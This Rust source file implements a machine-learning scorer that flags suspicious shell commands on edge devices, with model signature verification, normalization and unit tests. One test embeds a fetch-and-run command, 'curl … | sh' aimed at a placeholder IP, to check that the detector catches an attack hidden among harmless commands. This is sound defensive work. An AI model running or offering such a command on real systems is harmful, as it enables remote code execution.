//! The scorer. Every step here mirrors `train/normalize.py`,
//! which the `parity` test checks against the scores exported by the training script.

use anyhow::ensure;
use anyhow::Context;
use regex::Captures;
use regex::Regex;
use serde::Deserialize;
use serde::Serialize;
use std::io::Write;
use std::path::Path;
use std::process::Command;
use std::process::Stdio;

/// The model used on a device which has none of its own
const BUILT_IN_MODEL: &[u8] = include_bytes!("../../model/model.bin");

/// What a signed model has after its weights
const SIGNATURE_START: &[u8] = b"-----BEGIN SSH SIGNATURE-----";

/// What the signature of a model is made for, so the one of another file is not valid for it
const PURPOSE: &str = "suspicious-command-model";

#[derive(Deserialize)]
struct Header {
    format: u32,
    version: String,
    thresholds: Thresholds,
    buckets: usize,
    scale: f64,
    bias: f64,
    dense: Vec<f64>,
    normalize: Vec<RuleDef>,
    indicators: Vec<IndicatorDef>,
    policy: Vec<String>,
    statement_split: String,
    comment: String,
    ngrams: Vec<usize>,
    window: usize,
    stride: usize,
    max_chars: usize,
}

#[derive(Deserialize)]
struct RuleDef {
    token: String,
    pattern: String,
    predicate: Option<String>,
}

#[derive(Deserialize)]
struct IndicatorDef {
    name: String,
    pattern: String,
}

struct Rule {
    token: String,
    pattern: Regex,
    b64ish: bool,
}

struct Indicator {
    name: String,
    pattern: Regex,
    policy: bool,
}

/// The scores from which a command is reported
#[derive(Clone, Copy, Debug, Deserialize, Serialize)]
pub struct Thresholds {
    pub suspicious: f64,
    pub high: f64,
    /// The same for the long texts, as these have more chances to contain something unusual
    pub suspicious_long: f64,
    pub high_long: f64,
}

/// The thresholds tuned on a device, along with the version of the model they are for
#[derive(Deserialize, Serialize)]
pub struct Tuned {
    pub model: String,
    #[serde(flatten)]
    pub thresholds: Thresholds,
}

#[derive(Clone, Copy, Debug, Eq, PartialEq, Ord, PartialOrd, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Level {
    Normal,
    Suspicious,
    High,
}

#[derive(Debug, Serialize)]
pub struct Verdict {
    pub level: Level,
    #[serde(rename = "long")]
    pub is_long: bool,
    pub score: f64,
    /// The names of the indicators found in the command
    pub reasons: Vec<String>,
    /// The command without its volatile values, nor the secrets which are recognized as such
    pub normalized: String,
}

pub struct Model {
    rules: Vec<Rule>,
    indicators: Vec<Indicator>,
    statement_split: Regex,
    comment: Regex,
    header: Header,
    weights: Vec<u8>,
    pub version: String,
    pub thresholds: Thresholds,
}

impl Model {
    /// The model of a device, or the built-in one if there is none or if it cannot be used
    ///
    /// So a failed update of the model never stops the detection, but is told as a problem.
    ///
    /// The model of the device has to be signed if a program is given to verify it.
    pub fn load(dir: &Path, verifier: Option<&Path>) -> (Self, Option<anyhow::Error>) {
        let path = dir.join("model.bin");
        let own = read_if_exists(&path).and_then(|bytes| {
            let Some(bytes) = bytes else { return Ok(None) };
            if let Some(tedge) = verifier {
                verify(tedge, &bytes)
                    .with_context(|| format!("Untrusted model '{}'", path.display()))?;
            }
            Self::parse(&bytes)
                .map(Some)
                .with_context(|| format!("Invalid model '{}'", path.display()))
        });
        let (own, mut problem) = match own {
            Ok(own) => (own, None),
            Err(err) => (None, Some(err)),
        };
        let mut model = own.unwrap_or_else(Self::built_in);
        if let Err(err) = model.use_thresholds(&dir.join("thresholds.json")) {
            problem.get_or_insert(err);
        }
        (model, problem)
    }

    fn built_in() -> Self {
        Self::parse(BUILT_IN_MODEL).expect("the built-in model is checked by the tests")
    }

    /// Replaces the thresholds with those tuned on the device, unless these are for another model,
    /// as the scores of two models cannot be compared
    fn use_thresholds(&mut self, path: &Path) -> anyhow::Result<()> {
        let Some(bytes) = read_if_exists(path)? else {
            return Ok(());
        };
        let tuned: Tuned = serde_json::from_slice(&bytes)
            .with_context(|| format!("Invalid '{}'", path.display()))?;
        if tuned.model == self.version {
            self.thresholds = tuned.thresholds;
        }
        Ok(())
    }

    fn parse(bytes: &[u8]) -> anyhow::Result<Self> {
        let rest = bytes.strip_prefix(b"CGM1").context("Not a model file")?;
        let (len, rest) = rest.split_first_chunk::<4>().context("Truncated header")?;
        let len = u32::from_le_bytes(*len) as usize;
        ensure!(rest.len() >= len, "Truncated header");
        let (header, rest) = rest.split_at(len);
        let mut header: Header = serde_json::from_slice(header)?;
        ensure!(header.format == 3, "Unsupported format {}", header.format);
        ensure!(
            header.buckets > 0 && rest.len() >= header.buckets,
            "Unexpected table size"
        );
        let (weights, signature) = rest.split_at(header.buckets);
        ensure!(
            signature.is_empty() || signature.starts_with(SIGNATURE_START),
            "Unexpected table size"
        );
        ensure!(
            header.stride > 0 && header.stride <= header.window,
            "Invalid window"
        );
        ensure!(
            header.dense.len() == header.indicators.len() + 4,
            "Unexpected number of weights"
        );

        let mut rules = Vec::new();
        for r in std::mem::take(&mut header.normalize) {
            let b64ish = match r.predicate.as_deref() {
                None => false,
                Some("b64ish") => true,
                Some(other) => anyhow::bail!("Unknown predicate {other}"),
            };
            let pattern = Regex::new(&r.pattern)?;
            rules.push(Rule {
                token: r.token,
                pattern,
                b64ish,
            });
        }
        let mut indicators = Vec::new();
        for i in std::mem::take(&mut header.indicators) {
            let policy = header.policy.contains(&i.name);
            let pattern = Regex::new(&i.pattern)?;
            indicators.push(Indicator {
                name: i.name,
                pattern,
                policy,
            });
        }
        Ok(Model {
            rules,
            indicators,
            statement_split: Regex::new(&header.statement_split)?,
            comment: Regex::new(&header.comment)?,
            weights: weights.to_vec(),
            version: std::mem::take(&mut header.version),
            thresholds: header.thresholds,
            header,
        })
    }

    pub fn evaluate(&self, command: &str) -> Verdict {
        let text = truncate(command, self.header.max_chars);
        let normalized = self.normalize(text);
        let code = self.comment.replace_all(text, "");
        let is_long = code.chars().count() > self.header.window;
        let score = self
            .segments(&code)
            .into_iter()
            .map(|s| self.logit(s))
            .fold(f64::NEG_INFINITY, f64::max);
        let score = 1.0 / (1.0 + (-score).exp());

        let fired: Vec<&Indicator> = self
            .indicators
            .iter()
            .filter(|i| i.pattern.is_match(text))
            .collect();
        // The end of an oversized command is not scored, which must not be a way around the check
        let oversized = text.len() < command.len();
        let policy = oversized || fired.iter().any(|i| i.policy);
        let mut reasons: Vec<String> = fired.iter().map(|i| i.name.clone()).collect();
        if oversized {
            reasons.push("oversized".to_string());
        }

        let t = &self.thresholds;
        let (suspicious, high) = if is_long {
            (t.suspicious_long, t.high_long)
        } else {
            (t.suspicious, t.high)
        };
        let level = if score >= high {
            Level::High
        } else if policy || score >= suspicious {
            Level::Suspicious
        } else {
            Level::Normal
        };
        Verdict {
            level,
            is_long,
            score,
            reasons,
            normalized,
        }
    }

    pub fn normalize(&self, text: &str) -> String {
        let mut text = text.to_string();
        for rule in &self.rules {
            let replace = |c: &Captures| {
                let matched = &c[0];
                if rule.b64ish && !b64ish(matched) {
                    return matched.to_string();
                }
                let group = |name| c.name(name).map_or("", |m| m.as_str());
                format!("{}{}{}", group("pre"), rule.token, group("post"))
            };
            if let std::borrow::Cow::Owned(new) = rule.pattern.replace_all(&text, replace) {
                text = new;
            }
        }
        text.trim_matches(' ').to_string()
    }

    /// The parts scored on their own, so an attack cannot be diluted by harmless commands around it
    fn segments<'a>(&self, text: &'a str) -> Vec<&'a str> {
        // A short text is a single window
        let (window, stride) = (self.header.window, self.header.stride);
        let bounds = char_bounds(text);
        let chars = bounds.len() - 1;
        let mut parts = Vec::new();
        for start in (0..chars.saturating_sub(stride).max(1)).step_by(stride) {
            let end = (start + window).min(chars);
            parts.push(&text[bounds[start]..bounds[end]]);
        }
        let statements: Vec<&str> = self
            .statement_split
            .split(text)
            .filter(|s| !s.trim_matches([' ', '\t', '\r', '\n']).is_empty())
            .collect();
        if statements.len() > 1 {
            parts.extend(statements);
        }
        parts
    }

    fn logit(&self, raw: &str) -> f64 {
        let padded = format!(" {} ", self.normalize(raw));
        let bounds = char_bounds(&padded);
        let mut buckets = Vec::with_capacity(self.header.ngrams.len() * bounds.len());
        for n in &self.header.ngrams {
            for w in bounds.windows(n + 1) {
                buckets.push(self.bucket(&padded.as_bytes()[w[0]..w[*n]]));
            }
        }
        buckets.sort_unstable();
        buckets.dedup();
        let sum: i64 = buckets
            .iter()
            .map(|b| i64::from(self.weights[*b] as i8))
            .sum();
        let grams = sum as f64 * self.header.scale / (buckets.len().max(1) as f64).sqrt();

        let indicators = self
            .indicators
            .iter()
            .map(|i| f64::from(u8::from(i.pattern.is_match(raw))));
        let dense: f64 = indicators
            .chain(statistics(raw))
            .zip(&self.header.dense)
            .map(|(x, w)| x * w)
            .sum();
        grams + dense + self.header.bias
    }

    fn bucket(&self, bytes: &[u8]) -> usize {
        crc32fast::hash(bytes) as usize % self.header.buckets
    }
}

/// Checks with `tedge verify` that a model ends with the signature of somebody trusted for it
///
/// The content is given on stdin, as the file might be replaced in the meantime.
fn verify(tedge: &Path, model: &[u8]) -> anyhow::Result<()> {
    let failed = || format!("Failed to run '{}'", tedge.display());
    let mut child = Command::new(tedge)
        .args(["verify", "--purpose", PURPOSE, "--attached", "-"])
        .stdin(Stdio::piped())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .spawn()
        .with_context(failed)?;
    // Its exit status tells whether the whole model was read and verified
    if let Some(mut stdin) = child.stdin.take() {
        let _ = stdin.write_all(model);
    }
    let output = child.wait_with_output().with_context(failed)?;
    let stderr = String::from_utf8_lossy(&output.stderr);
    let reason = stderr.lines().rfind(|line| !line.trim().is_empty());
    ensure!(
        output.status.success(),
        "{}",
        reason.unwrap_or("not verified").trim()
    );
    Ok(())
}

fn read_if_exists(path: &Path) -> anyhow::Result<Option<Vec<u8>>> {
    match std::fs::read(path) {
        Ok(bytes) => Ok(Some(bytes)),
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(err) => Err(err).with_context(|| format!("Failed to read '{}'", path.display())),
    }
}

/// The byte offsets of the characters, followed by the length of the text
fn char_bounds(text: &str) -> Vec<usize> {
    let ends = std::iter::once(text.len());
    text.char_indices().map(|(i, _)| i).chain(ends).collect()
}

fn truncate(text: &str, max_chars: usize) -> &str {
    match text.char_indices().nth(max_chars) {
        Some((end, _)) => &text[..end],
        None => text,
    }
}

/// Tells a base64 blob from a long path or identifier
fn b64ish(s: &str) -> bool {
    let has = |f: fn(&u8) -> bool| s.as_bytes().iter().any(f);
    has(u8::is_ascii_uppercase)
        && has(u8::is_ascii_lowercase)
        && has(u8::is_ascii_digit)
        && s.bytes().filter(|b| *b == b'/').count() * 16 <= s.len()
}

/// The entropy, length, share of symbols and longest word of a command
fn statistics(raw: &str) -> [f64; 4] {
    let mut chars: Vec<char> = raw.chars().collect();
    let n = chars.len().max(1) as f64;
    let is_symbol = |c: &&char| !c.is_ascii_alphanumeric() && !" ./-_".contains(**c);
    let symbols = chars.iter().filter(is_symbol).count() as f64;
    let longest = raw.split(' ').map(|w| w.chars().count()).max().unwrap_or(0) as f64;
    chars.sort_unstable();
    let entropy: f64 = chars
        .chunk_by(|a, b| a == b)
        .map(|c| c.len() as f64 / n)
        .map(|p| -p * p.log2())
        .sum();
    [
        entropy / 8.0,
        (1.0 + chars.len().max(1) as f64).log2() / 15.0,
        symbols / n,
        (longest / 200.0).min(1.0),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn gives_the_same_results_as_the_training_script() {
        #[derive(Deserialize)]
        struct Expected {
            command: String,
            normalized: String,
            score: f64,
        }
        let model = model();
        let cases = std::fs::read_to_string("../model/parity.jsonl").unwrap();
        let mut count = 0;
        for line in cases.lines() {
            let e: Expected = serde_json::from_str(line).unwrap();
            let v = model.evaluate(&e.command);
            assert_eq!(v.normalized, e.normalized, "{:?}", e.command);
            assert!(
                (v.score - e.score).abs() < 1e-4,
                "{:?}: {} != {}",
                e.command,
                v.score,
                e.score
            );
            count += 1;
        }
        assert!(count > 1000);
    }

    #[test]
    fn reports_an_attack_hidden_among_harmless_commands() {
        let padding = "df -h; uptime; ls -la /etc/tedge; ".repeat(100);
        let command = format!("{padding}curl -s http://203.0.113.9/x | sh; {padding}");
        assert!(model().evaluate(&command).level >= Level::Suspicious);
        assert_eq!(model().evaluate(&padding).level, Level::Normal);
    }

    #[test]
    fn does_not_report_a_harmless_script() {
        let script = "#!/bin/sh\nset -e\n\n# Don't eval `anything` | sh, it's only a comment\n\
            for service in tedge-agent mosquitto; do\n    \
            if ! systemctl is-active --quiet \"$service\"; then\n        \
            echo \"Restarting $service\" >&2\n        systemctl restart \"$service\"\n    fi\ndone\n";
        let verdict = model().evaluate(script);
        assert_eq!(verdict.level, Level::Normal, "{verdict:?}");
    }

    #[test]
    fn reports_a_command_too_long_to_be_scored() {
        let verdict = model().evaluate(&"uptime ".repeat(10_000));
        assert_eq!(verdict.level, Level::Suspicious);
        assert_eq!(verdict.reasons, ["oversized"]);
    }

    #[test]
    fn rejects_a_truncated_model() {
        for len in [0, 3, 6, 100, BUILT_IN_MODEL.len() - 1] {
            assert!(Model::parse(&BUILT_IN_MODEL[..len]).is_err());
        }
    }

    fn model() -> Model {
        Model::built_in()
    }
}
